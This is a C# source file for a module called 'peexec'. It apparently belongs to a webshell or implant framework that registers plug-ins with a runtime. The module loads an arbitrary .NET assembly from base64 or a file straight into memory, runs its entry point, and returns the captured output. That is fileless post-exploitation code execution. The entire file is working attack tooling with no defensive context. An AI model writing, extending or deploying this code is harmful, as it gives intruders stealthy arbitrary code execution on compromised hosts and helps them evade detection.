using System;
using System.Collections;
using System.Collections.Generic;
using System.Diagnostics;
using System.IO;
using System.Net;
using System.Reflection;
using System.Runtime.InteropServices;
using System.Text;
using System.Threading;
using System.Data;
using System.Data.Common;
using System.Drawing;
using System.Drawing.Imaging;
using System.IO.Compression;
using System.Net.Sockets;
using System.Security.Principal;
using System.CodeDom.Compiler;
using System.Security.Cryptography;
using System.Text.RegularExpressions;
using System.Web;
using System.Web.Hosting;
using System.Web.Caching;
using System.Xml;
using Microsoft.CSharp;
using Microsoft.Win32;

namespace Kx7Qm
{
    public sealed class PeExecModule
    {
        public object execute(IDictionary<string, object> args)
        {
            string b64 = Util2.Str(args, new string[] { "assemblyBytes", "assemblyBase64", "bytes", "base64", "assembly" }, "");
            string path = Util2.Str(args, new string[] { "assemblyFile", "path", "file" }, "");
            string argLine = Util2.Str(args, new string[] { "args", "arguments", "commandLine", "command" }, "");
            string name = Util2.Str(args, new string[] { "name" }, "assembly.dll");
            try
            {
                byte[] bytes;
                if (b64.Length > 0) bytes = Wb64.Decode(b64);
                else if (path.Length > 0) bytes = File.ReadAllBytes(path);
                else return Util2.Err("assemblyBytes is required");
                Assembly asm = Assembly.Load(bytes);
                MethodInfo ep = asm.EntryPoint;
                TextWriter oldOut = Console.Out;
                TextWriter oldErr = Console.Error;
                StringWriter sw = new StringWriter();
                int exitCode = 0;
                try
                {
                    Console.SetOut(sw);
                    Console.SetError(sw);
                    if (ep == null)
                    {
                        return Util2.Err("assembly has no entry point");
                    }
                    ParameterInfo[] ps = ep.GetParameters();
                    object[] inv = ps.Length == 0 ? null : new object[] { SplitArgs(argLine) };
                    object rv = ep.Invoke(null, inv);
                    if (rv is int) exitCode = (int)rv;
                }
                catch (Exception ex)
                {
                    Exception inner = ex is TargetInvocationException && ex.InnerException != null ? ex.InnerException : ex;
                    sw.WriteLine("[!] " + inner.ToString());
                    exitCode = 1;
                }
                finally
                {
                    Console.SetOut(oldOut);
                    Console.SetError(oldErr);
                }
                string text = sw.ToString();
                Dictionary<string, object> o = new Dictionary<string, object>();
                o["success"] = exitCode == 0;
                o["exitCode"] = exitCode;
                o["output"] = text;
                o["outputBase64"] = Wb64.Encode(Encoding.UTF8.GetBytes(text));
                o["size"] = bytes.Length;
                o["name"] = name;
                return o;
            }
            catch (Exception ex)
            {
                return Util2.Err(ex.Message);
            }
        }

        private static string[] SplitArgs(string text)
        {
            if (string.IsNullOrEmpty(text)) return new string[0];
            List<string> list = new List<string>();
            StringBuilder cur = new StringBuilder();
            bool inQuote = false;
            for (int i = 0; i < text.Length; i++)
            {
                char c = text[i];
                if (c == '"') inQuote = !inQuote;
                else if (char.IsWhiteSpace(c) && !inQuote)
                {
                    if (cur.Length > 0) { list.Add(cur.ToString()); cur.Length = 0; }
                }
                else cur.Append(c);
            }
            if (cur.Length > 0) list.Add(cur.ToString());
            return list.ToArray();
        }
    }

    public static class ExtEntry
    {
        public static void Register()
        {
            Runtime.RegisterModule("peexec", new PeExecModule());
        }
    }
}
